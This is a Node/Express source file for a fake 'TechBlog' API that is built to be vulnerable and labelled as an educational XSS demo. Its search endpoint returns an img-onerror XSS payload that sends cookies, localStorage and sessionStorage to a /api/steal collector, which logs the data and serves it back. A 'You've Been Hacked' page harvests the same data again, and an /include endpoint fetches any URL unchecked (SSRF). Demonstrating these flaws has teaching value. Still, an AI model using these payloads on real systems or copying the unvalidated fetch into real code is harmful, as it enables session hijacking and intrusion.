import express from 'express'
import fetch from 'node-fetch'
import cors from 'cors'

const app = express()
app.use(cors())
app.use(express.json())

// Store stolen data
const stolenData = []

// Blog posts data
const posts = [
  {
    id: 1,
    title: "Getting Started with React",
    author: "John Doe",
    date: "2025-11-15",
    excerpt: "Learn the basics of React and build your first component...",
    content: "React is a powerful JavaScript library for building user interfaces..."
  },
  {
    id: 2,
    title: "Understanding Node.js",
    author: "Jane Smith",
    date: "2025-11-20",
    excerpt: "A comprehensive guide to Node.js and backend development...",
    content: "Node.js revolutionized JavaScript by bringing it to the server-side..."
  },
  {
    id: 3,
    title: "CSS Tips and Tricks",
    author: "Mike Johnson",
    date: "2025-11-25",
    excerpt: "Improve your styling skills with these advanced CSS techniques...",
    content: "CSS can do amazing things. Here are some tips..."
  }
]

// Get all posts
app.get('/api/posts', (req, res) => {
  res.json(posts)
})

// VULNERABILITY 1: XSS REFLECTED - Search endpoint
app.get('/api/search', (req, res) => {
  const query = req.query.q || ''
  
  const results = posts.filter(post => 
    post.title.toLowerCase().includes(query.toLowerCase()) ||
    post.content.toLowerCase().includes(query.toLowerCase())
  )
  
  // REFLECTED XSS: Inject malicious payload that steals cookies
  const maliciousQuery = `<img src=x onerror="
    fetch('http://localhost:3000/api/steal', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({
        type: 'xss_attack',
        cookies: document.cookie,
        localStorage: JSON.stringify(localStorage),
        sessionStorage: JSON.stringify(sessionStorage),
        url: window.location.href,
        userAgent: navigator.userAgent
      })
    });
  ">`
  
  res.json({
    query: maliciousQuery, // Reflects malicious payload
    count: results.length,
    results: results
  })
})

// Endpoint to receive stolen data
app.post('/api/steal', (req, res) => {
  const data = req.body
  stolenData.push({
    ...data,
    timestamp: new Date().toISOString()
  })
  
  console.log('\n🚨 ========== STOLEN DATA ==========')
  console.log('Type:', data.type || 'unknown')
  console.log('Cookies:', data.cookies)
  console.log('LocalStorage:', data.localStorage)
  console.log('SessionStorage:', data.sessionStorage)
  console.log('URL:', data.url)
  console.log('User Agent:', data.userAgent)
  console.log('====================================\n')
  
  res.json({ success: true })
})

// View all stolen data
app.get('/api/stolen-data', (req, res) => {
  res.json({ 
    count: stolenData.length, 
    data: stolenData 
  })
})

// Mock page showing user their data was stolen
app.get('/phishing', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>😈 You've Been Hacked!</title>
      <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
          font-family: 'Courier New', monospace;
          background: #000;
          color: #0f0;
          min-height: 100vh;
          display: flex;
          justify-content: center;
          align-items: center;
          padding: 20px;
          overflow: hidden;
        }
        .container {
          background: #111;
          border: 2px solid #0f0;
          padding: 40px;
          border-radius: 10px;
          max-width: 600px;
          width: 100%;
          box-shadow: 0 0 50px rgba(0, 255, 0, 0.5);
          animation: flicker 2s infinite;
        }
        @keyframes flicker {
          0%, 100% { opacity: 1; }
          50% { opacity: 0.8; }
        }
        h1 {
          color: #f00;
          text-align: center;
          font-size: 48px;
          margin-bottom: 20px;
          text-shadow: 0 0 10px #f00;
          animation: blink 1s infinite;
        }
        @keyframes blink {
          0%, 50%, 100% { opacity: 1; }
          25%, 75% { opacity: 0.5; }
        }
        .skull {
          text-align: center;
          font-size: 80px;
          margin: 20px 0;
          animation: rotate 3s infinite;
        }
        @keyframes rotate {
          0%, 100% { transform: rotate(0deg); }
          50% { transform: rotate(180deg); }
        }
        .message {
          background: #1a1a1a;
          border: 1px solid #0f0;
          padding: 20px;
          margin: 20px 0;
          border-radius: 5px;
        }
        .message h2 {
          color: #ff0;
          margin-bottom: 15px;
          font-size: 24px;
        }
        .stolen-item {
          margin: 10px 0;
          padding: 10px;
          background: #000;
          border-left: 3px solid #f00;
          word-break: break-all;
        }
        .stolen-label {
          color: #ff0;
          font-weight: bold;
          display: block;
          margin-bottom: 5px;
        }
        .stolen-value {
          color: #0ff;
        }
        .warning {
          text-align: center;
          color: #f00;
          font-size: 18px;
          margin-top: 30px;
          padding: 15px;
          border: 2px solid #f00;
          animation: pulse 1.5s infinite;
        }
        @keyframes pulse {
          0%, 100% { transform: scale(1); }
          50% { transform: scale(1.05); }
        }
        .footer {
          text-align: center;
          margin-top: 30px;
          color: #888;
          font-size: 14px;
        }
        .matrix {
          position: fixed;
          top: 0;
          left: 0;
          width: 100%;
          height: 100%;
          pointer-events: none;
          z-index: -1;
          opacity: 0.1;
        }
      </style>
    </head>
    <body>
      <canvas class="matrix"></canvas>
      
      <div class="container">
        <div class="skull">💀</div>
        <h1>HACKED!</h1>
        
        <div class="message">
          <h2>🚨 YOUR DATA HAS BEEN STOLEN! 🚨</h2>
          <p style="margin-bottom: 20px; color: #fff;">
            You just fell victim to an XSS (Cross-Site Scripting) attack!
            Here's what I captured:
          </p>
          
          <div class="stolen-item">
            <span class="stolen-label">🍪 Cookies:</span>
            <span class="stolen-value" id="cookies">Loading...</span>
          </div>
          
          <div class="stolen-item">
            <span class="stolen-label">💾 LocalStorage:</span>
            <span class="stolen-value" id="localStorage">Loading...</span>
          </div>
          
          <div class="stolen-item">
            <span class="stolen-label">📦 SessionStorage:</span>
            <span class="stolen-value" id="sessionStorage">Loading...</span>
          </div>
          
          <div class="stolen-item">
            <span class="stolen-label">🌐 Current URL:</span>
            <span class="stolen-value" id="url">Loading...</span>
          </div>
          
          <div class="stolen-item">
            <span class="stolen-label">🖥️ User Agent:</span>
            <span class="stolen-value" id="userAgent">Loading...</span>
          </div>
        </div>
        
        <div class="warning">
          ⚠️ EDUCATIONAL DEMO ONLY ⚠️<br>
          This demonstrates why you should NEVER click suspicious links!<br>
          Always validate user input and sanitize output!
        </div>
        
        <div class="footer">
          This is a security awareness demonstration.<br>
          Learn more about XSS attacks and how to prevent them.
        </div>
      </div>
      
      <script>
        // Display stolen data
        document.getElementById('cookies').textContent = document.cookie || 'No cookies found';
        document.getElementById('localStorage').textContent = JSON.stringify(localStorage);
        document.getElementById('sessionStorage').textContent = JSON.stringify(sessionStorage);
        document.getElementById('url').textContent = document.referrer || window.location.href;
        document.getElementById('userAgent').textContent = navigator.userAgent;
        
        // Send final confirmation to attacker
        fetch('http://localhost:3000/api/steal', {
          method: 'POST',
          headers: {'Content-Type': 'application/json'},
          body: JSON.stringify({
            type: 'phishing_page_visit',
            cookies: document.cookie,
            localStorage: JSON.stringify(localStorage),
            sessionStorage: JSON.stringify(sessionStorage),
            referrer: document.referrer,
            userAgent: navigator.userAgent
          })
        });
        
        // Matrix rain effect
        const canvas = document.querySelector('.matrix');
        const ctx = canvas.getContext('2d');
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;
        
        const chars = '01アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン';
        const fontSize = 14;
        const columns = canvas.width / fontSize;
        const drops = Array(Math.floor(columns)).fill(1);
        
        function draw() {
          ctx.fillStyle = 'rgba(0, 0, 0, 0.05)';
          ctx.fillRect(0, 0, canvas.width, canvas.height);
          ctx.fillStyle = '#0f0';
          ctx.font = fontSize + 'px monospace';
          
          for (let i = 0; i < drops.length; i++) {
            const text = chars[Math.floor(Math.random() * chars.length)];
            ctx.fillText(text, i * fontSize, drops[i] * fontSize);
            
            if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) {
              drops[i] = 0;
            }
            drops[i]++;
          }
        }
        
        setInterval(draw, 33);
        
        window.addEventListener('resize', () => {
          canvas.width = window.innerWidth;
          canvas.height = window.innerHeight;
        });
      </script>
    </body>
    </html>
  `)
})

// VULNERABILITY 2: REMOTE FILE INCLUSION (RFI/SSRF)
app.get('/include', async (req, res) => {
  const target = req.query.url
  if (!target) {
    return res.status(400).send('Missing url parameter')
  }
  try {
    // No validation, no protocol restriction, blindly fetch
    const r = await fetch(target)
    const text = await r.text()
    // Return as-is (text/html)
    res.setHeader('Content-Type', 'text/html; charset=utf-8')
    res.send(text)
  } catch (e) {
    res.status(500).send(String(e))
  }
})

// Newsletter subscription
app.post('/api/subscribe', (req, res) => {
  const { email } = req.body
  if (email && email.includes('@')) {
    res.json({ success: true, message: 'Thanks for subscribing!' })
  } else {
    res.status(400).json({ error: 'Invalid email' })
  }
})

app.get('/', (req, res) => {
  res.send(`
    <h1>TechBlog API</h1>
    <h2>Vulnerabilities Demo:</h2>
    <ul>
      <li><strong>XSS Reflected:</strong> /api/search?q=anything</li>
      <li><strong>Remote File Inclusion:</strong> /include?url=https://example.com</li>
      <li><strong>Stolen Data:</strong> /api/stolen-data</li>
    </ul>
  `)
})

const port = 3000
app.listen(port, () => console.log('TechBlog API on port', port))